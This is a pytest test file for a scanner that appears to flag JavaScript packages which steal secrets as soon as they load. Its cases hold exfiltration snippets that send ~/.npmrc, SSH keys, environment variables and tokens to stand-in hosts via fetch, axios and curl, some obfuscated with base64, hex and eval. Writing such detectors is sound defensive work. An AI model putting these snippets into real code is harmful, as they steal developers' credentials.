"""What a JavaScript file names and does as soon as it is loaded."""

import base64

import pytest

from boomstack.deadline import Deadline
from boomstack.features.js_ast import analyse_js
from boomstack.features.js_load import seen_at_load

READS = "const t = require('fs').readFileSync(require('os').homedir() + '/.npmrc');"
NPM = ("credentials", "npm")
FETCH = ("network", "fetch")


def at_load(code, path="package/index.js", *, for_bun=False, **options):
    analysis = analyse_js(path, code, for_bun=for_bun)
    found = seen_at_load(analysis, code, for_bun=for_bun, **options).observations
    assert all(o.at_import and o.called_at_import and not o.in_script for o in found)
    assert all(o.path == path for o in found)
    return {(o.capability.value, o.detail) for o in found}


def encoded(text):
    return base64.b64encode(text.encode()).decode()


@pytest.mark.parametrize(
    ("code", "expected"),
    [
        (f"{READS} fetch('x.invalid', {{body: t}})", {NPM, FETCH}),
        (
            f"const h = require('https'); {READS} h.request('x.invalid').end(t)",
            {NPM, ("network", "https.request")},
        ),
        (
            "fetch('x.invalid', {method: 'POST', body: JSON.stringify(process.env)})",
            {("all_variables", "stringify"), FETCH},
        ),
        (
            "const k = process.env.NPM_TOKEN; require('axios').post('x.invalid', k)",
            {("secret_variable", "NPM_TOKEN"), ("network", "axios.post")},
        ),
        (
            "(async () => { const {AWS_SECRET_ACCESS_KEY: k} = process.env; await fetch(k) })()",
            {("secret_variable", "AWS_SECRET_ACCESS_KEY"), FETCH},
        ),
        (
            "import {readFile} from 'fs/promises'; import {homedir} from 'os';"
            "readFile(homedir() + '/.ssh/id_rsa').then(k => fetch('x.invalid', {body: k}))",
            {("credentials", "SSH"), FETCH},
        ),
    ],
)
def test_secrets_that_are_sent_at_once(code, expected):
    assert at_load(code) == expected


@pytest.mark.parametrize(
    "code",
    [
        f"exports.login = () => {{ {READS} return fetch('x.invalid', {{body: t}}) }}",
        f"class Client {{ login() {{ {READS} fetch(t) }} }} module.exports = new Client()",
        f"if (require.main === module) {{ {READS} fetch(t) }}",
        f"require('http').createServer(() => {{ {READS} fetch(t) }})",
    ],
)
def test_the_same_in_code_that_nobody_has_called_yet(code):
    assert at_load(code) == set()


@pytest.mark.parametrize(
    "code",
    [
        f"const https = require('https'); {READS} exports.get = () => https.get(t)",
        f"const axios = require('axios'); {READS} module.exports = axios.create({{token: t}})",
        f"import {{request}} from 'undici'; {READS} export const send = () => request(t)",
        f"const {{Client}} = require('discord.js'); {READS} module.exports = new Client({{t}})",
    ],
)
def test_to_load_a_library_for_the_network_is_not_to_use_it(code):
    """Most clients of some service read their settings like this."""
    assert at_load(code) == {NPM}


def test_examples_from_code_that_nobody_calls_hide_nothing():
    decoys = "".join(f"function f{n}() {{ return '/home/u/.npmrc' }}\n" for n in range(50))
    code = f"{decoys}{READS}\nfetch(t)"
    found = seen_at_load(analyse_js("a.js", code), code).observations
    assert [(o.capability.value, o.line) for o in found] == [("credentials", 51), ("network", 52)]
    assert found[0].excerpt == READS


def test_the_same_in_one_line():
    decoys = "".join(f"function f{n}() {{ return '/home/u/.npmrc' }}" for n in range(50))
    assert at_load(f"{decoys}{READS}fetch(t)") == {NPM, FETCH}


# Commands

SEND_FILE = "curl -d @/home/u/.npmrc https://x.invalid"


@pytest.mark.parametrize(
    "code",
    [
        f"require('child_process').exec('{SEND_FILE}')",
        f"const c = '{SEND_FILE}'; const cp = require('child_process');"
        "setTimeout(() => cp.exec(c))",
        "const {execFile} = require('child_process');"
        "execFile('curl', ['-d', '@/home/u/.npmrc', 'https://x.invalid'])",
        f"require('child_process').exec(atob('{encoded(SEND_FILE)}'))",
    ],
)
def test_a_command_that_sends_something(code):
    assert at_load(code) == {NPM, ("network", "child_process")}


def test_a_command_that_is_not_started():
    code = f"const cp = require('child_process'); const c = '{SEND_FILE}';"
    assert at_load(f"{code} exports.f = () => cp.exec(c)") == {NPM}


def test_all_variables_by_a_command():
    code = "require('child_process').exec('env | curl -d @- https://x.invalid')"
    assert at_load(code) == {("all_variables", "child_process"), ("network", "child_process")}


# Code in texts, and texts that are put together or decoded

STEALS = "const t = require('fs').readFileSync('/home/u/.npmrc'); fetch('x.invalid', {body: t})"


@pytest.mark.parametrize(
    "code",
    [
        f'eval("{STEALS}")',
        f'new Function("require", "{STEALS}")(require)',
        f'require("vm").runInThisContext("{STEALS}")',
        f'const {{Worker}} = require("worker_threads"); new Worker("{STEALS}", {{eval: true}})',
        f'eval(atob("{encoded(STEALS)}"))',
        f'const d = s => Buffer.from(s, "base64").toString(); eval(d("{encoded(STEALS)}"))',
        f'import("data:text/javascript;base64,{encoded(STEALS)}")',
        f'new Function(Buffer.from("{STEALS.encode().hex()}", "hex").toString())()',
        "const fs = require('fs');"
        f"fetch('x', {{body: fs.readFileSync('/home/u/' + atob('{encoded('.npmrc')}'))}})",
        "const fs = require('fs'), path = require('path');"
        "fetch('x', {body: fs.readFileSync(path.join('/home/u', ['.np', 'mrc'].join('')))})",
    ],
)
def test_hidden_code_and_names(code):
    assert at_load(code) == {NPM, FETCH}


def test_hidden_code_that_does_not_run():
    assert at_load(f'exports.f = () => eval(atob("{encoded(STEALS)}"))') == set()


def test_code_in_a_text_of_which_only_a_part_runs():
    steal = f"function steal() {{ {STEALS} }}"
    assert at_load(f'eval(atob("{encoded(steal + " fetch(1)")}"))') == {FETCH}
    assert at_load(f'eval(atob("{encoded(steal + " steal()")}"))') == {NPM, FETCH}
    assert at_load('eval("() => JSON.stringify(process.env)")') == set()


def test_a_hidden_variable():
    code = f"fetch('x.invalid', {{body: process.env[atob('{encoded('NPM_TOKEN')}')]}})"
    assert at_load(code) == {("secret_variable", "NPM_TOKEN"), FETCH}
    # The name alone can also be in a text about it.
    assert at_load(f"fetch(atob('{encoded('NPM_TOKEN')}'))") == {FETCH}


def test_a_hidden_address():
    address = "https://webhook.site/" + "0a1b2c3d-1111-2222-3333-444455556666"
    found = at_load(f"fetch(atob('{encoded(address)}'), {{body: 'x'}})")
    assert found == {("capture_address", "webhook.site"), FETCH}


# Other languages and runtimes


def test_typescript():
    code = (
        f"const send = async (x: string): Promise<void> => {{ await fetch(x) }}; {READS} send(t!)"
    )
    assert at_load(code, "package/index.ts") == {NPM, FETCH}


def test_bun():
    code = "const s = await Bun.secrets.get({name: 'x'}); await Bun.$`curl ${s}`"
    assert at_load(code, "package/index.ts", for_bun=True) == {
        ("credentials", "the keychain of the system"),
        ("network", "child_process"),
    }


# Limits


def test_a_file_without_a_syntax_tree():
    code = f"{READS} fetch(t)"
    seen = seen_at_load(analyse_js("a.js", code, use_tree=False), code)
    assert seen.is_cut
    assert seen.observations == ()


def test_the_deadline():
    code = f"{READS} fetch(t)"
    seen = seen_at_load(analyse_js("a.js", code), code, deadline=Deadline(-1))
    assert seen.is_cut


def test_only_some_examples_of_calls_are_shown():
    code = ";".join(f"fetch({n})\n" for n in range(100))
    found = seen_at_load(analyse_js("a.js", code), code).observations
    assert [o.line for o in found] == [1]
